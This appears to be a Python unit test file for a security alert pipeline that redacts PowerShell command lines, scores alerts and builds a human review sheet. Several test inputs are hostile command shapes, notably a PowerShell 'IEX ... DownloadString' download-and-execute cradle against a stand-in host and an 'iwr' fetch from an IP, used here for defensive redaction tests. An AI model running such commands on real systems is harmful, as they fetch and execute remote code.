import csv
import json
import tempfile
import unittest
from pathlib import Path

from scripts.build_alert_review_sheet import FIELDNAMES, build_review_sheet
from scripts.score_alerts import score_alert_file
from src.redaction import redact_command_line, summarize_command_line


PROJECT_ROOT = Path(__file__).resolve().parents[1]
ALERTS = PROJECT_ROOT / "data" / "processed" / "v1_alerts.jsonl"
REAL_LOG = PROJECT_ROOT / "third_party" / "attack_data" / "datasets" / "attack_techniques" / "T1059.001" / "atomic_red_team" / "windows-sysmon.log"
SCORING_CONFIG = PROJECT_ROOT / "config" / "risk_scoring_v1.yml"


class RedactionTests(unittest.TestCase):
    def test_url_is_redacted_but_detection_keyword_remains(self):
        result = redact_command_line("powershell IEX (New-Object Net.WebClient).DownloadString('https://secret.example/a.ps1')")
        self.assertIn("IEX", result)
        self.assertIn("DownloadString", result)
        self.assertIn("<REDACTED_URL>", result)
        self.assertNotIn("secret.example", result)

    def test_ip_is_redacted(self):
        result = redact_command_line("iwr http://192.0.2.10/a; ping 198.51.100.8")
        self.assertNotIn("192.0.2.10", result)
        self.assertNotIn("198.51.100.8", result)
        self.assertIn("<REDACTED_IP>", result)

    def test_account_and_hostname_arguments_are_redacted(self):
        result = redact_command_line(r"powershell DOMAIN\alice -ComputerName server.example.local IEX test")
        self.assertIn("<REDACTED_ACCOUNT>", result)
        self.assertIn("-ComputerName <REDACTED_HOST>", result)
        self.assertNotIn("alice", result)
        self.assertNotIn("server.example.local", result)

    def test_windows_path_is_redacted(self):
        result = redact_command_line(r"powershell -File C:\Users\alice\script.ps1")
        self.assertIn("<REDACTED_PATH>", result)
        self.assertNotIn("alice", result)

    def test_long_encoded_payload_is_replaced(self):
        payload = "A" * 120
        result = redact_command_line("powershell -enc " + payload)
        self.assertIn("-enc <ENCODED_PAYLOAD:length=120>", result)
        self.assertNotIn(payload, result)

    def test_excerpt_length_is_bounded_and_hash_is_full(self):
        summary = summarize_command_line("powershell IEX " + "x" * 400)
        self.assertLessEqual(len(summary.command_line_redacted_excerpt), 160)
        self.assertEqual(summary.command_line_length, 415)
        self.assertEqual(len(summary.command_line_hash), 64)


class ReviewAndScoredOutputTests(unittest.TestCase):
    def test_scored_jsonl_output(self):
        with tempfile.TemporaryDirectory() as directory:
            output = Path(directory) / "scored.jsonl"
            distribution = Path(directory) / "distribution.json"
            result = score_alert_file(ALERTS, output, distribution, SCORING_CONFIG)
            rows = [json.loads(line) for line in output.read_text(encoding="utf-8").splitlines()]
        self.assertEqual(result["statistics"]["successfully_scored"], 29)
        self.assertEqual(len(rows), 29)
        self.assertIn("risk_assessment", rows[0])
        self.assertEqual(rows[0]["scoring_version"], "1.0")

    @unittest.skipUnless(
        REAL_LOG.is_file(),
        "requires the optional Splunk Attack Data windows-sysmon.log integration fixture",
    )
    def test_review_sheet_has_29_rows_and_default_human_fields(self):
        with tempfile.TemporaryDirectory() as directory:
            scored = Path(directory) / "scored.jsonl"
            distribution = Path(directory) / "distribution.json"
            review = Path(directory) / "review.csv"
            score_alert_file(ALERTS, scored, distribution, SCORING_CONFIG)
            result = build_review_sheet(ALERTS, scored, REAL_LOG, review)
            with review.open(encoding="utf-8-sig", newline="") as handle:
                rows = list(csv.DictReader(handle))
        self.assertEqual(result, {"alerts_read": 29, "rows_written": 29, "field_count": len(FIELDNAMES)})
        self.assertEqual(len(rows), 29)
        self.assertTrue(all(row["review_status"] == "unreviewed" for row in rows))
        self.assertTrue(all(not row[field] for row in rows for field in ("human_label", "human_severity", "review_reason", "reviewer_notes")))
        self.assertTrue(all(len(row["command_line_redacted_excerpt"]) <= 160 for row in rows))
        self.assertTrue(all(len(row["command_line_hash"]) == 64 for row in rows))
        baseline = {
            item["alert_id"]: item["command_line_summary"]
            for item in (json.loads(line) for line in ALERTS.read_text(encoding="utf-8").splitlines())
        }
        for row in rows:
            digest, length = baseline[row["alert_id"]].split(";")
            self.assertTrue(row["command_line_hash"].startswith(digest.split(":", 1)[1]))
            self.assertEqual(int(row["command_line_length"]), int(length.split(":", 1)[1]))

    def test_review_sheet_does_not_contain_full_raw_command_field(self):
        self.assertNotIn("command_line", FIELDNAMES)
        self.assertIn("command_line_redacted_excerpt", FIELDNAMES)


if __name__ == "__main__":
    unittest.main()
